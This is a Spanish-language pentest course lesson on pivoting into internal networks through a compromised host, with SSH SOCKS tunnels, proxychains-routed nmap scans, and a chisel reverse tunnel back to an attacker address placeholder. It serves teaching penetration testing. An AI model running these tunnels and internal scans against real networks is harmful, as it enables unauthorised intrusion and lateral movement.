# 🔀 Pivoting y movimiento de red

<img src="../0-assets/03-pivoting.svg" alt="Pivoting" width="100%">

---

## 🎯 Objetivos de aprendizaje

- Entender el pivoting hacia redes internas
- Usar túneles y redirección de puertos
- Enumerar una red desde dentro
- Conocer las herramientas clave

---

## 📚 Llegar a lo que no se ve

El equipo que comprometiste suele tener acceso a **otras** redes que tú, desde fuera, no ves: la red interna, un segmento de servidores, bases de datos. El **pivoting** usa ese equipo como **puente** para alcanzarlas.

```
tu Kali → [equipo comprometido] → red interna (no accesible directamente)
```

---

## 🚇 Túneles y redirección

| Técnica | Qué hace |
| --- | --- |
| **Port forwarding (SSH)** | Redirige un puerto remoto a tu máquina |
| **Dynamic (SOCKS)** | Un proxy que enruta cualquier conexión |
| **chisel** | Túnel sobre HTTP/WebSocket (atraviesa firewalls) |
| **ligolo-ng** | Pivoting moderno con interfaz de red virtual |

```bash
# SOCKS por SSH
ssh -D 1080 usuario@equipo_comprometido
# Enrutar herramientas por el proxy
proxychains nmap -sT 10.10.20.X
```

**proxychains** fuerza a cualquier herramienta a pasar por el túnel.

---

## 🔗 chisel (cuando no hay SSH)

```bash
# En tu Kali (servidor)
chisel server -p 8000 --reverse
# En el equipo comprometido (cliente)
chisel client TU_IP:8000 R:socks
```

Esto abre un SOCKS a través del equipo comprometido, útil cuando no hay SSH o hay un firewall de salida.

---

## 🔎 Enumerar desde dentro

Una vez con el túnel, descubres la red interna:

```bash
# A través del proxy
proxychains nmap -sT -Pn 10.10.20.0/24
# Hosts vivos, servicios, nuevos objetivos
```

Cada equipo nuevo puede dar más credenciales y más pivots: el pentest se **expande** hacia dentro.

---

## 🧭 Pivoting y Active Directory

En un dominio (semanas 18-19), el pivoting es esencial: el DC y los servidores valiosos suelen estar en segmentos internos. Comprometes un equipo de usuario, pivotas a la red de servidores y de ahí al DC.

---

## ✅ Comprueba que entendiste

1. ¿Qué problema resuelve el pivoting?
2. ¿Para qué sirve proxychains?
3. ¿Cuándo usarías chisel en vez de un túnel SSH?

[← Persistencia](02-persistencia.md) · [Siguiente: Exfiltración y limpieza →](04-exfiltracion-limpieza.md)